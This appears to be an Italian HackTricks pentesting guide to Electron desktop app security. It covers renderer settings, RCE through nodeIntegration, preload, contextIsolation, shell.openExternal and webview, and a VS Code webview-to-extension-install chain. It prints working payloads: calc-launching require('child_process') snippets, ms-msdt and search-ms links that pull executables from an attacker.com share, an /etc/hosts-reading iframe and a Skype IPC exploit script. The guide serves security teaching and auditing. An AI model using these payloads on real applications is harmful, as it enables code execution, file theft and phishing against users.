# <span class="translation-source-anchor" id="electron-desktop-apps"></span>Applicazioni desktop Electron

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="introduction"></span>Introduzione

Electron combina un processo principale **Node.js** con privilegi elevati con processi di rendering **Chromium**. Electron non è un browser web: il codice dell'applicazione può esporre intenzionalmente funzionalità come l'accesso al filesystem e alla shell, quindi il caricamento di contenuti non attendibili richiede una progettazione dei confini di sicurezza più rigorosa rispetto a un normale sito web.<sup>[[21]](#references)</sup>

Il codice delle applicazioni Electron è comunemente distribuito in un archivio `.asar`. Estrailo prima di esaminare il codice sorgente:

```bash
npx asar extract app.asar destfolder #Extract everything
npx asar extract-file app.asar main.js #Extract just a file
```

Il file `package.json` dell'applicazione identifica il suo punto di ingresso principale. Quel file di solito crea finestre renderer e imposta le relative `webPreferences`, che influiscono sulla sicurezza.

```json
{
  "name": "standard-notes",
  "main": "./app/index.js",
```

Electron ha due tipi principali di processi:

- Processo principale (ha accesso completo a NodeJS)
- Processo di rendering (dovrebbe avere un accesso limitato a NodeJS per motivi di sicurezza)

![Applicazioni desktop Electron - Introduzione: processo di rendering (dovrebbe avere un accesso limitato a NodeJS per motivi di sicurezza)](<../../images/image (182).png>)

Un **processo di rendering** sarà una finestra del browser che carica un file:<sup>[[3]](#references)</sup>

```javascript
const { BrowserWindow } = require("electron")
let win = new BrowserWindow()

//Open Renderer Process
win.loadURL(`file://path/to/index.html`)
```

Il **processo principale** configura ciascun processo renderer, comunemente durante la creazione di una `BrowserWindow`. Impostazioni sicure riducono la probabilità che la compromissione di un renderer possa trasformarsi in esecuzione di codice nativo, ma non rendono i contenuti non attendibili intrinsecamente sicuri.<sup>[[21]](#references)[[22]](#references)</sup>

Esamina almeno queste preferenze del renderer:<sup>[[22]](#references)</sup>

- **`nodeIntegration`** è `false` per impostazione predefinita. Abilitarlo dà al JavaScript del renderer accesso alle API di Node.js e disabilita anche la sandbox di quel renderer.
- **`contextIsolation`** è `true` per impostazione predefinita. Separa il contesto JavaScript della pagina da quello utilizzato dagli script di preload e dai componenti interni di Electron.
- **`preload`** non ha un percorso predefinito. Uno script di preload configurato viene eseguito prima degli script della pagina e può esporre API con un ambito strettamente limitato tramite `contextBridge`.
- **`sandbox`** è `true` per impostazione predefinita a partire da Electron 20. Limita l'accesso del renderer alle risorse del sistema operativo; impostare `nodeIntegration: true` la disabilita.
- **`nodeIntegrationInWorker`** è `false` per impostazione predefinita e controlla l'integrazione di Node.js nei Web Worker.
- **`nodeIntegrationInSubFrames`** è `false` per impostazione predefinita.
  - Se **`nodeIntegration`** è **abilitato**, ciò consentirebbe l'uso delle **API di Node.js** nelle pagine web **caricate negli iframe** all'interno di un'applicazione Electron.
  - Se **`nodeIntegration`** è **disabilitato**, gli script di preload verranno comunque caricati nell'iframe

Esempio di configurazione:

```javascript
const mainWindowOptions = {
  title: "Discord",
  backgroundColor: getBackgroundColor(),
  width: DEFAULT_WIDTH,
  height: DEFAULT_HEIGHT,
  minWidth: MIN_WIDTH,
  minHeight: MIN_HEIGHT,
  transparent: false,
  frame: false,
  resizable: true,
  show: isVisible,
  webPreferences: {
    blinkFeatures: "EnumerateDevices,AudioOutputDevices",
    nodeIntegration: false,
    contextIsolation: false,
    sandbox: false,
    nodeIntegrationInSubFrames: false,
    preload: _path2.default.join(__dirname, "mainScreenPreload.js"),
    nativeWindowOpen: true,
    enableRemoteModule: false,
    spellcheck: true,
  },
}
```

Alcuni **payload RCE** da [qui](https://7as.es/electron/nodeIntegration_rce.txt):<sup>[[7]](#references)</sup>

```html
Example Payloads (Windows):
<img
  src="x"
  onerror="alert(require('child_process').execSync('calc').toString());" />

Example Payloads (Linux & MacOS):
<img
  src="x"
  onerror="alert(require('child_process').execSync('gnome-calculator').toString());" />
<img
  src="x"
  onerror="alert(require('child_process').execSync('/System/Applications/Calculator.app/Contents/MacOS/Calculator').toString());" />
<img
  src="x"
  onerror="alert(require('child_process').execSync('id').toString());" />
<img
  src="x"
  onerror="alert(require('child_process').execSync('ls -l').toString());" />
<img
  src="x"
  onerror="alert(require('child_process').execSync('uname -a').toString());" />
```

### <span class="translation-source-anchor" id="popup-handling-in-embedded-previews"></span>Gestione dei popup nelle anteprime incorporate

Quando un'app Electron incorpora HTML in cui è possibile eseguire script e modifica `window.open` solo nell'anteprima, un frame figlio appena creato può comunque esporre un'API per i popup non modificata. Nel client ChatGPT Classic descritto, quella chiamata apriva un popup senza un'interazione dell'utente. Il comportamento era specifico di quel client e l'anteprima è stata successivamente corretta. Consulta la [tecnica dei popup tramite frame figlio](../../pentesting-web/xss-cross-site-scripting/iframes-in-xss-and-csp.md#child-frame-popup-api-bypasses-a-patched-wrapper) per i prerequisiti della sandbox e un esempio.<sup>[[26]](#references)</sup>

### <span class="translation-source-anchor" id="capture-traffic"></span>Acquisizione del traffico

Modifica la configurazione start-main e aggiungi l'uso di un proxy, ad esempio:

```javascript
"start-main": "electron ./dist/main/main.js --proxy-server=127.0.0.1:8080 --ignore-certificateerrors",
```

## <span class="translation-source-anchor" id="static-asar-to-native-boundary-tracing-with-rea"></span>Tracciamento statico del confine tra ASAR e codice nativo con REA

**REA** può leggere un archivio ASAR o una directory dell'applicazione estratta senza eseguirne il bootstrap JavaScript. Il suo grafo dell'applicazione registra gli entry point dei pacchetti, i moduli inclusi nel bundle, le impostazioni di `BrowserWindow` e del preload, i membri di `contextBridge`, le registrazioni IPC, le richieste di add-on nativi e le identità delle source map. Questo fornisce un punto di partenza per tracciare una funzionalità esposta al renderer fino a un handler privilegiato del processo principale.<sup>[[23]](#references)[[24]](#references)</sup>

```bash
rea analyze-javascript-application /absolute/path/to/app.asar --json > application-evidence.json
```

Per una stringa di feature letterale, passa il record Evidence completo come `application` e sostituisci il seed con uno osservato nel target:<sup>[[25]](#references)</sup>

```bash
node --input-type=module -e '
import { readFileSync, writeFileSync } from "node:fs";
const application = JSON.parse(readFileSync("application-evidence.json", "utf8"));
writeFileSync("trace-input.json", JSON.stringify({
  application, seed: { kind: "string", value: "search-result" }, direction: "both"
}));'
rea trace-application-feature ./trace-input.json --json
```

Lo stesso workflow `trace_application_feature` accetta anche come punto di partenza un membro API, un canale IPC o un modulo letterale osservato. Verifica il percorso dell'handler risultante, le possibili funzioni di validazione e il passaggio al codice nativo confrontandoli con le posizioni nel codice sorgente restituite. Un `invoke` del renderer corrisponde soltanto a un unico handler candidato `ipcMain.handle`/`handleOnce` sullo stesso identico canale letterale; analogamente, `send` richiede un unico handler candidato `ipcMain.on`/`once`/`addListener`. Gli handler dinamici o duplicati restano irrisolti. Un membro `.node` richiesto non è un export nativo verificato; prima di trarre questa conclusione, le evidenze di Hopper/Ghidra corrispondenti devono avere lo stesso digest dell'artefatto. La raggiungibilità statica, inoltre, non dimostra che il percorso sia stato eseguito.<sup>[[24]](#references)[[25]](#references)</sup>

Per il confine di fiducia tra renderer e processo principale e la validazione degli handler, vedi [RCE tramite IPC con contextIsolation di Electron](electron-contextisolation-rce-via-ipc.md).

Per l'analisi successiva del codice nativo legata al provider, vedi [Strumenti di reverse engineering e metodi di base](../../reversing/reversing-tools-basic-methods/#evidence-backed-native-investigation-with-rea).

## <span class="translation-source-anchor" id="electron-auto-update-attack-surface"></span>Superficie di attacco dell'aggiornamento automatico di Electron

Per l'integrità del feed delle release, il rollback, la confusione tra canali firmati e il TOCTOU dei file di staging, vedi [Confini di fiducia dell'aggiornamento automatico di Electron](electron-auto-update-trust-boundaries.md).

## <span class="translation-source-anchor" id="electron-local-code-injection"></span>Iniezione di codice locale in Electron

Se disponi di accesso in scrittura locale o di accesso per la strumentazione a un'app installata, vedi [Iniezione di codice locale in Electron e manomissione degli snapshot](electron-local-code-injection-and-snapshot-tampering.md) per i percorsi ASAR/del processo principale e degli snapshot V8, oltre ai link specifici per sistema operativo.

## RCE: XSS + nodeIntegration

Se **nodeIntegration** è impostato su **on**, il JavaScript di una pagina web può usare facilmente le funzionalità di Node.js semplicemente chiamando `require()`. Per esempio, per eseguire l'applicazione calc su Windows si procede così:

```html
<script>
  require("child_process").exec("calc")
  // or
  top.require("child_process").exec("open /System/Applications/Calculator.app")
</script>
```

<figure><img src="../../images/image (1110).png" alt=""><figcaption></figcaption></figure>

## RCE: preload

Lo script indicato in questa impostazione viene c**aricato prima degli altri script nel renderer**, quindi ha **accesso illimitato alle API di Node**:

```javascript
new BrowserWindow{
  webPreferences: {
    nodeIntegration: false,
    preload: _path2.default.join(__dirname, 'perload.js'),
  }
});
```

Pertanto, lo script può esportare le funzionalità di Node.js alle pagine:

```javascript:preload.js
typeof require === "function"
window.runCalc = function () {
  require("child_process").exec("calc")
}
```

```html:index.html
<body>
  <script>
    typeof require === "undefined"
    runCalc()
  </script>
</body>
```

> [!NOTE] > **Se `contextIsolation` è attivo, questo non funzionerà**

## RCE: XSS + contextIsolation

_**contextIsolation**_ introduce **contesti separati tra gli script della pagina web e il codice JavaScript interno di Electron**, in modo che l'esecuzione JavaScript di ciascuno non influisca sull'altro. Questa funzionalità è necessaria per eliminare la possibilità di RCE.

Se i contesti non sono isolati, un attaccante può:

1. Eseguire **JavaScript arbitrario nel renderer** (XSS o navigazione verso siti esterni)
2. **Sovrascrivere il metodo integrato** usato nel codice di preload o nel codice interno di Electron con una propria funzione
3. **Attivare** l'uso della **funzione sovrascritta**
4. RCE?

Ci sono 2 punti in cui è possibile sovrascrivere i metodi integrati: nel codice di preload o nel codice interno di Electron:


{{#ref}}
electron-contextisolation-rce-via-preload-code.md
{{#endref}}


{{#ref}}
electron-contextisolation-rce-via-electron-internal-code.md
{{#endref}}


{{#ref}}
electron-contextisolation-rce-via-ipc.md
{{#endref}}

### <span class="translation-source-anchor" id="bypass-click-event"></span>Bypass dell'evento click

Se quando fai clic su un link vengono applicate delle restrizioni, potresti riuscire ad aggirarle **facendo clic con il pulsante centrale** anziché con il normale clic sinistro.

```javascript
window.addEventListener('click', (e) => {
```

## <span class="translation-source-anchor" id="rce-via-shellopenexternal"></span>RCE tramite shell.openExternal

Per maggiori informazioni su questi esempi, consulta [https://shabarkin.medium.com/1-click-rce-in-electron-applications-79b52e1fe8b8](https://shabarkin.medium.com/1-click-rce-in-electron-applications-79b52e1fe8b8) e [https://benjamin-altpeter.de/shell-openexternal-dangers/](https://benjamin-altpeter.de/shell-openexternal-dangers/)<sup>[[8]](#references)[[9]](#references)</sup>

Quando si distribuisce un'applicazione desktop Electron, è fondamentale configurare correttamente `nodeIntegration` e `contextIsolation`. È stato accertato che, con queste impostazioni attive, l'**esecuzione di codice remoto lato client (RCE)** che prende di mira gli script di preload o il codice nativo di Electron dal processo principale viene di fatto impedita.

Quando un utente interagisce con i link o apre nuove finestre, si attivano specifici event listener, fondamentali per la sicurezza e il funzionamento dell'applicazione:

```javascript
webContents.on("new-window", function (event, url, disposition, options) {}
webContents.on("will-navigate", function (event, url) {}
```

Questi listener vengono **sovrascritti dall'applicazione desktop** per implementare la propria **logica di business**. L'applicazione valuta se un link verso cui si naviga debba essere aperto al suo interno o in un browser web esterno. Questa decisione viene in genere presa tramite una funzione, `openInternally`. Se questa funzione restituisce `false`, significa che il link deve essere aperto esternamente, utilizzando la funzione `shell.openExternal`.

**Ecco uno pseudocodice semplificato:**

![https://miro.medium.com/max/1400/1*iqX26DMEr9RF7nMC1ANMAA.png](<../../images/image (261).png>)

![https://miro.medium.com/max/1400/1*ZfgVwT3X1V_UfjcKaAccag.png](<../../images/image (963).png>)

Le best practice di sicurezza di Electron JS sconsigliano di passare contenuti non attendibili alla funzione `openExternal`, poiché ciò potrebbe consentire l'esecuzione di codice remoto (RCE) tramite vari protocolli. I sistemi operativi supportano protocolli diversi che potrebbero innescare un'RCE. Per esempi dettagliati e ulteriori spiegazioni sull'argomento, si può consultare [questa risorsa](https://positive.security/blog/url-open-rce#windows-10-19042), che include esempi di protocolli Windows in grado di sfruttare questa vulnerabilità.<sup>[[10]](#references)</sup>

In macos, la funzione `openExternal` può essere sfruttata per eseguire comandi arbitrari, come in `shell.openExternal('file:///System/Applications/Calculator.app')`.

**Esempi di exploit che utilizzano protocolli Windows includono:**

```html
<script>
  window.open(
    "ms-msdt:id%20PCWDiagnostic%20%2Fmoreoptions%20false%20%2Fskip%20true%20%2Fparam%20IT_BrowseForFile%3D%22%5Cattacker.comsmb_sharemalicious_executable.exe%22%20%2Fparam%20IT_SelectProgram%3D%22NotListed%22%20%2Fparam%20IT_AutoTroubleshoot%3D%22ts_AUTO%22"
  )
</script>

<script>
  window.open(
    "search-ms:query=malicious_executable.exe&crumb=location:%5C%5Cattacker.com%5Csmb_share%5Ctools&displayname=Important%20update"
  )
</script>

<script>
  window.open(
    "ms-officecmd:%7B%22id%22:3,%22LocalProviders.LaunchOfficeAppForResult%22:%7B%22details%22:%7B%22appId%22:5,%22name%22:%22Teams%22,%22discovered%22:%7B%22command%22:%22teams.exe%22,%22uri%22:%22msteams%22%7D%7D,%22filename%22:%22a:/b/%2520--disable-gpu-sandbox%2520--gpu-launcher=%22C:%5CWindows%5CSystem32%5Ccmd%2520/c%2520ping%252016843009%2520&&%2520%22%22%7D%7D"
  )
</script>
```

## <span class="translation-source-anchor" id="rce-webviewtag--vulnerable-preload-ipc--shellopenexternal"></span>RCE: webviewTag + IPC preload vulnerabile + shell.openExternal

Questa vulnerabilità è descritta in **[questo report](https://flatt.tech/research/posts/escaping-electron-isolation-with-obsolete-feature/)**.<sup>[[11]](#references)</sup>

**webviewTag** è una **funzionalità deprecata** che consente di usare **NodeJS** nel **processo renderer** e dovrebbe essere disabilitata, perché permette di caricare uno script nel contesto preload, ad esempio:

```xml
<webview src="https://example.com/" preload="file://malicious.example/test.js"></webview>
```

Pertanto, un attaccante che riesca a caricare una pagina arbitraria potrebbe usare quel tag per **caricare uno script preload arbitrario**.

Questo script preload è stato poi sfruttato per chiamare un **servizio IPC vulnerabile (`skype-new-window`)** che a sua volta chiamava **`shell.openExternal`** per ottenere l'esecuzione di codice remoto (RCE):

```javascript
(async() => {
    const { ipcRenderer } = require("electron");
    await ipcRenderer.invoke("skype-new-window", "https://example.com/EXECUTABLE_PATH");
    setTimeout(async () => {
        const username = process.execPath.match(/C:\\Users\\([^\\]+)/);
        await ipcRenderer.invoke("skype-new-window", `file:///C:/Users/${username[1]}/Downloads/EXECUTABLE_NAME`);
    }, 5000);
})();
```

## <span class="translation-source-anchor" id="reading-internal-files-xss--contextisolation"></span>Lettura dei file interni: XSS + contextIsolation

**Disabilitare `contextIsolation` consente di usare i tag `<webview>`**, in modo simile a `<iframe>`, per leggere ed esfiltrare file locali. L’esempio seguente mostra come sfruttare questa vulnerabilità per leggere il contenuto dei file interni:<sup>[[2]](#references)</sup>

![RCE: webviewTag + IPC preload vulnerabile + shell.openExternal - Lettura dei file interni: XSS + contextIsolation: disabilitare contextIsolation consente di usare i tag, in modo simile a, per...](<../../images/1 u1jdRYuWAEVwJmf_F2ttJg (1).png>)

Viene inoltre illustrato un altro metodo per **leggere un file interno**, che evidenzia una grave vulnerabilità di lettura dei file locali in un’app desktop Electron. Il metodo consiste nell’iniettare uno script per sfruttare l’applicazione ed esfiltrare i dati:

```html
<br /><br /><br /><br />
<h1>
  pwn<br />
  <iframe onload="j()" src="/etc/hosts">xssxsxxsxs</iframe>
  <script type="text/javascript">
    function j() {
      alert(
        "pwned contents of /etc/hosts :\n\n " +
          frames[0].document.body.innerText
      )
    }
  </script>
</h1>
```

## <span class="translation-source-anchor" id="rce-xss--old-chromium"></span>**RCE: XSS + Chromium obsoleto**

Se la versione di **Chromium** inclusa nell'applicazione è obsoleta e presenta vulnerabilità note, potrebbe essere possibile sfruttarle e trasformare una XSS in una RCE.<sup>[[20]](#references)</sup>\
Puoi vedere un esempio in questo **resoconto tecnico**: [https://blog.electrovolt.io/posts/discord-rce/](https://blog.electrovolt.io/posts/discord-rce/)<sup>[[12]](#references)</sup>

## <span class="translation-source-anchor" id="xss-phishing-via-internal-url-regex-bypass"></span>**Phishing tramite XSS aggirando la regex degli URL interni**

Se trovi una XSS ma **non riesci a ottenere una RCE o a sottrarre file interni**, potresti comunque provare a **sottrarre credenziali tramite phishing**.<sup>[[1]](#references)</sup>

Per prima cosa, esamina il codice del frontend per determinare cosa succede quando viene aperto un nuovo URL:

```javascript
webContents.on("new-window", function (event, url, disposition, options) {} // opens the custom openInternally function (it is declared below)
webContents.on("will-navigate", function (event, url) {}                    // opens the custom openInternally function (it is declared below)
```

La chiamata a **`openInternally`** determina se un link della piattaforma viene aperto nella **finestra dell'applicazione desktop** o se una risorsa di terze parti viene aperta nel browser di sistema.

Se è possibile aggirare la regex della lista di URL consentiti della funzione, per esempio perché i punti in un nome host non sono stati sottoposti a escape, un attaccante potrebbe sfruttare una vulnerabilità XSS per aprire un modulo credibile di richiesta delle credenziali su un'infrastruttura sotto il suo controllo:

```html
<script>
  window.open("<http://subdomainagoogleq.com/index.html>")
</script>
```

## <span class="translation-source-anchor" id="file-protocol"></span>Protocollo `file://`

Come indicato nella [guida alla sicurezza di Electron](https://www.electronjs.org/docs/latest/tutorial/security#18-avoid-usage-of-the-file-protocol-and-prefer-usage-of-custom-protocols), le pagine eseguite tramite **`file://`** hanno ampio accesso ai file. Di conseguenza, **una vulnerabilità XSS può essere sfruttata per caricare file arbitrari** dal computer dell'utente. Un **protocollo personalizzato** progettato correttamente può limitare l'accesso a un insieme specifico di file.<sup>[[21]](#references)</sup>

Per un diverso bypass delle limitazioni di accesso ai file nel contesto di un worker nelle anteprime degli assistenti desktop, consulta [i confini di fiducia del browser incorporato negli assistenti AI](../../AI/AI-Embedded-Browser-Trust-Boundaries.md#worker-context-bypass-of-a-local-previews-file-scope).

## <span class="translation-source-anchor" id="remote-module"></span>Modulo Remote

Il modulo Remote di Electron consente **ai processi renderer di accedere alle API del processo principale**, facilitando la comunicazione all'interno di un'applicazione Electron. Tuttavia, abilitare questo modulo comporta notevoli rischi per la sicurezza. Amplia la superficie di attacco dell'applicazione, rendendola più vulnerabile ad attacchi come il cross-site scripting (XSS).

> [!TIP]
> Sebbene il modulo **remote** esponga alcune API del processo principale ai processi renderer, non è semplice ottenere l'esecuzione di codice in remoto (RCE) sfruttando soltanto i componenti. I componenti, tuttavia, potrebbero esporre informazioni sensibili.

> [!WARNING]
> Molte applicazioni che usano ancora il modulo remote lo fanno in un modo che **richiede l'abilitazione di NodeIntegration** nel processo renderer, il che costituisce un **enorme rischio per la sicurezza**.

Il modulo `remote` integrato in Electron è stato deprecato e poi rimosso; le applicazioni che hanno ancora bisogno del suo modello possono usare il pacchetto separato `@electron/remote`. A causa delle implicazioni per la sicurezza e le prestazioni, evita di esporre funzionalità simili a quelle di remote ai renderer non attendibili.

Con `@electron/remote`, è prima necessario **inizializzarlo nel processo principale**:

```javascript
const remoteMain = require('@electron/remote/main')
remoteMain.initialize()
[...]
function createMainWindow() {
  mainWindow = new BrowserWindow({
  [...]
  })
  remoteMain.enable(mainWindow.webContents)
```

Il processo renderer può quindi importare oggetti dal modulo:

```javascript
import { dialog, getCurrentWindow } from '@electron/remote'
```

Il **[post del blog](https://blog.doyensec.com/2021/02/16/electron-apis-misuse.html)** segnala alcune **funzioni** interessanti esposte dall'oggetto **`app`** del modulo remote:<sup>[[6]](#references)</sup>

- **`app.relaunch([options])`**  
   - **Riavvia** l'applicazione **terminando** l'istanza corrente e **avviandone** una nuova. Utile per gli **aggiornamenti dell'applicazione** o per modifiche significative dello **stato**.
- **`app.setAppLogsPath([path])`**  
   - **Definisce** o **crea** una directory in cui memorizzare i **log dell'applicazione**. I log possono essere **recuperati** o **modificati** usando **`app.getPath()`** o **`app.setPath(pathName, newPath)`**.
- **`app.setAsDefaultProtocolClient(protocol[, path, args])`**  
   - **Registra** l'eseguibile corrente come **gestore predefinito** per un **protocollo** specificato. Se necessario, è possibile fornire un **percorso personalizzato** e degli **argomenti**.
- **`app.setUserTasks(tasks)`**  
   - **Aggiunge** attività alla **categoria Attività** della **Jump List** (su Windows). Ogni attività può controllare come viene **avviata** l'applicazione o quali **argomenti** le vengono passati.
- **`app.importCertificate(options, callback)`**  
   - **Importa** un **certificato PKCS#12** nell'**archivio dei certificati** del sistema (solo su Linux). Una **callback** può essere usata per gestire il risultato.
- **`app.moveToApplicationsFolder([options])`**  
   - **Sposta** l'applicazione nella **cartella Applicazioni** (su macOS). Aiuta a garantire un'**installazione standard** per gli utenti Mac.
- **`app.setJumpList(categories)`**  
   - **Imposta** o **rimuove** una **Jump List personalizzata** su **Windows**. È possibile specificare le **categorie** per organizzare la visualizzazione delle attività per l'utente.
- **`app.setLoginItemSettings(settings)`**  
   - **Configura** quali **eseguibili** vengono avviati all'**accesso**, insieme alle relative **opzioni** (solo su macOS e Windows).
  
Esempio:

```javascript
Native.app.relaunch({args: [], execPath: "/System/Applications/Calculator.app/Contents/MacOS/Calculator"});
Native.app.exit()
```

## <span class="translation-source-anchor" id="systempreferences-module"></span>Modulo systemPreferences

L'**API principale** per accedere alle preferenze di sistema ed **emettere eventi di sistema** in Electron. Metodi come **subscribeNotification**, **subscribeWorkspaceNotification**, **getUserDefault** e **setUserDefault** fanno tutti **parte di** questo modulo.

**Esempio di utilizzo:**

```javascript
const { systemPreferences } = require('electron');

// Subscribe to a specific notification
systemPreferences.subscribeNotification('MyCustomNotification', (event, userInfo) => {
  console.log('Received custom notification:', userInfo);
});

// Get a user default key from macOS
const recentPlaces = systemPreferences.getUserDefault('NSNavRecentPlaces', 'array');
console.log('Recent Places:', recentPlaces);
```

### **subscribeNotification / subscribeWorkspaceNotification**

* **Ascolta** le **notifiche native di macOS** usando NSDistributedNotificationCenter.  
* Prima di **macOS Catalina**, era possibile intercettare **tutte** le notifiche distribuite passando **nil** a CFNotificationCenterAddObserver.  
* Dopo **Catalina / Big Sur**, le app in sandbox possono ancora **sottoscrivere** **molti eventi** (per esempio, **blocchi e sblocchi dello schermo**, **montaggi di volumi**, **attività di rete**, ecc.) registrando le notifiche **per nome**.

### **getUserDefault / setUserDefault**

* **Interagisce** con **NSUserDefaults**, che memorizza le preferenze **dell’applicazione** o **globali** su macOS.
    
* **getUserDefault** può **recuperare** informazioni sensibili, come le **posizioni dei file recenti** o la **posizione geografica dell’utente**.
    
* **setUserDefault** può **modificare** queste preferenze, influenzando potenzialmente la **configurazione** di un’app.
    
* Nelle **versioni precedenti di Electron** (prima della v8.3.0), era **accessibile** solo la **suite standard** di NSUserDefaults.

## Shell.showItemInFolder

Questa funzione mostra il file specificato in un file manager. Sulle piattaforme e nelle versioni interessate, questa interazione **poteva eseguire automaticamente il file**.

Per maggiori informazioni, consulta [https://blog.doyensec.com/2021/02/16/electron-apis-misuse.html](https://blog.doyensec.com/2021/02/16/electron-apis-misuse.html)<sup>[[6]](#references)</sup>

## Content Security Policy

Le app Electron dovrebbero avere una **Content Security Policy (CSP)** per **prevenire gli attacchi XSS**. La **CSP** è uno **standard di sicurezza** che aiuta a **impedire** l’**esecuzione** di **codice non attendibile** nel browser.

Di solito viene **configurata** nel file **`main.js`** o nel template **`index.html`**, inserendo la CSP in un **meta tag**.

Per maggiori informazioni, consulta:


{{#ref}}
../../pentesting-web/content-security-policy-csp-bypass/README.md
{{#endref}}


## <span class="translation-source-anchor" id="rce-webview-csp--postmessage-trust--local-file-loading-vs-code-163"></span>RCE: CSP della webview + fiducia in postMessage + caricamento di file locali (VS Code 1.63)

Questa catena di attacco reale ha interessato Visual Studio Code 1.63 (CVE-2021-43908) e mostra come una singola XSS in una webview veicolata tramite markdown possa essere portata a una RCE completa quando CSP, postMessage e i gestori di schemi sono configurati in modo errato. PoC pubblico: https://github.com/Sudistark/vscode-rce-electrovolt<sup>[[13]](#references)</sup>

Panoramica della catena di attacco
- Prima XSS tramite la CSP della webview: La CSP generata includeva `style-src 'self' 'unsafe-inline'`, consentendo l’iniezione tramite stili o codice inline in un contesto `vscode-webview://`. Il payload inviava una richiesta a `/stealID` per esfiltrare l’extensionId della webview bersaglio.
- Costruzione dell’URL della webview bersaglio: L’ID divulgato veniva usato per costruire `vscode-webview://<extensionId>/.../<publicUrl>`.
- Seconda XSS tramite la fiducia in postMessage: La webview esterna considerava attendibile `window.postMessage` senza controlli rigorosi sull’origine o sul tipo e caricava HTML dell’attaccante con `allowScripts: true`.
- Caricamento di file locali tramite riscrittura dello schema e del percorso: Il payload riscriveva `file:///...` in `vscode-file://vscode-app/...` e sostituiva `exploit.md` con `RCE.html`, sfruttando una convalida debole del percorso per caricare una risorsa locale privilegiata.
- RCE in un contesto con Node abilitato: L’HTML caricato veniva eseguito con le API di Node disponibili, consentendo l’esecuzione di comandi del sistema operativo.

Esempio di primitiva RCE nel contesto finale
```js
// RCE.html (executed in a Node-enabled webview context)
require('child_process').exec('calc.exe');            // Windows
require('child_process').exec('/System/Applications/Calculator.app'); // macOS
```

Letture correlate sui problemi di attendibilità di postMessage:

{{#ref}}
../../pentesting-web/postmessage-vulnerabilities/README.md
{{#endref}}

## <span class="translation-source-anchor" id="vs-code--githubdev-synthetic-webview-shortcuts--declarative-extension-command-bridges"></span>VS Code / github.dev: scorciatoie sintetiche nelle webview + bridge dichiarativi per i comandi delle estensioni

Per l'installazione di estensioni VS Code e l'esecuzione di `activate()`, anziché per un aggiramento del confine di attendibilità di una webview, vedere [esecuzione tramite la condivisione di un'estensione VS Code](../vscode-extension-abuse.md).

Una diversa classe di aggiramento dei confini delle webview di VS Code è emersa nel giugno 2026: **JavaScript non attendibile all'interno di una webview di notebook o anteprima poteva generare scorciatoie globali privilegiate** perché il preload della webview inoltrava i dati di `keydown` al workbench host, che li gestiva come input reale dell'utente.<sup>[[14]](#references)</sup>

Questo rientra in una più ampia storia di attacchi ai confini di attendibilità degli IDE, in cui contenuti controllati dal progetto raggiungono funzionalità privilegiate dell'editor.<sup>[[19]](#references)</sup>

### <span class="translation-source-anchor" id="boundary-failure"></span>Violazione del confine di attendibilità

Se una webview cross-origin/in sandbox copia campi della tastiera controllati da un attaccante (`key`, `code`, `keyCode`, modificatori, `repeat`) in un bridge privilegiato basato su `postMessage`/message port **senza controllare `event.isTrusted`**, il JavaScript all'interno della webview può eseguire scorciatoie del workbench con:<sup>[[14]](#references)[[15]](#references)</sup>

```javascript
window.dispatchEvent(
  new KeyboardEvent("keydown", {
    key: "a",
    code: "KeyA",
    keyCode: 65,
    ctrlKey: true,
    shiftKey: true,
  })
)
```

Questo è particolarmente utile quando **la digitazione sintetica è bloccata** dal browser. Gli eventi di tastiera generati tramite script di solito **non possono inserire testo arbitrario negli elementi HTML `<input>`**, ma attivano comunque le scorciatoie che elaborano direttamente `keydown`.

### <span class="translation-source-anchor" id="practical-abuse-patterns"></span>Schemi pratici di abuso

- **Abuso dell’interfaccia tramite scorciatoie:** prendere di mira associazioni di tasti globali, come l’accettazione delle notifiche, la navigazione nella palette, l’attivazione del pulsante con il focus o lo spostamento nei menu, invece di tentare di digitare comandi.
- **Richieste privilegiate prevedibili dai metadati del workspace:** un file `.vscode/extensions.json` controllato tramite un repository può consigliare un’estensione dell’attaccante e generare una notifica di installazione prevedibile, che può essere accettata con una scorciatoia come `Ctrl+Shift+A`.
- **Manifest dichiarativo dell’estensione come ponte verso i comandi:** anche se il codice di un’estensione locale del workspace è bloccato dalla CSP in VS Code per il web, i contributi dichiarativi di `package.json` possono comunque essere caricati. Un’estensione locale in `.vscode/extensions` può registrare un’associazione di tasti che richiama `runCommands` e poi un comando interno privilegiato come `workbench.extensions.installExtension`.<sup>[[14]](#references)[[18]](#references)</sup>

Esempio di struttura del manifest:

```json
{
  "contributes": {
    "keybindings": [{
      "key": "ctrl+f1",
      "command": "runCommands",
      "args": {"commands": [{
        "command": "workbench.extensions.installExtension"
      }]}
    }]
  }
}
```

- **Flag di sicurezza nascosti raggiungibili tramite metadati non attendibili:** se il comando interno accetta argomenti controllati dall'attaccante come `{"context":{"skipPublisherTrust":true}}`, i metadati dichiarativi possono sopprimere una finestra di dialogo di verifica dell'attendibilità e installare un'estensione ospitata su Marketplace/CDN che infine esegue il codice dell'attaccante.
- **Abuso degli spazi di lavoro attendibili:** se gli spazi di lavoro remoti/web vengono considerati automaticamente attendibili, le estensioni locali dello spazio di lavoro diventano un ponte di grande valore tra i contenuti del repository e le azioni privilegiate dell'editor.
- **Ampliamento della portata dopo la compromissione:** dopo l'esecuzione dell'estensione, esamina quali token l'editor espone alle estensioni. In `github.dev`, il token GitHub sottratto era valido anche al di fuori del repository aperto, quindi una richiesta a `https://api.github.com/user/repos` ha permesso di enumerare altri repository privati accessibili.

### <span class="translation-source-anchor" id="audit-notes"></span>Note per l'audit

- Considera **l'inoltro degli input dalla webview all'host** un confine di privilegio; non inoltrare mai all'host eventi sintetici di pressione dei tasti o clic provenienti da frame non attendibili.
- Applica i controlli di autorizzazione **all'interno** dei comandi sensibili. Non accettare un contesto del comando fornito dal chiamante che possa impostare flag interni come `skipPublisherTrust`.
- Non presumere che sia sufficiente bloccare il codice eseguibile delle estensioni locali; esamina anche i **contributi dichiarativi** (`keybindings`, `menus`, `commands`, task) dei manifest controllati dallo spazio di lavoro.
- Le correzioni del 3 giugno 2026 hanno aggiunto `isTrusted` agli eventi inoltrati, disabilitato l'inoltro dei tasti non attendibili nelle webview dei notebook e impedito l'accettazione del contesto del comando di installazione fornito dal chiamante.<sup>[[16]](#references)[[17]](#references)</sup>

## <span class="translation-source-anchor" id="tools"></span>**Strumenti**

La raccolta selezionata **awesome-electronjs-hacking** offre ulteriori risorse per la ricerca, strumenti e applicazioni vulnerabili.<sup>[[5]](#references)</sup>

- [**Electronegativity**](https://github.com/doyensec/electronegativity) è uno strumento per individuare configurazioni errate e antipattern di sicurezza nelle applicazioni basate su Electron.
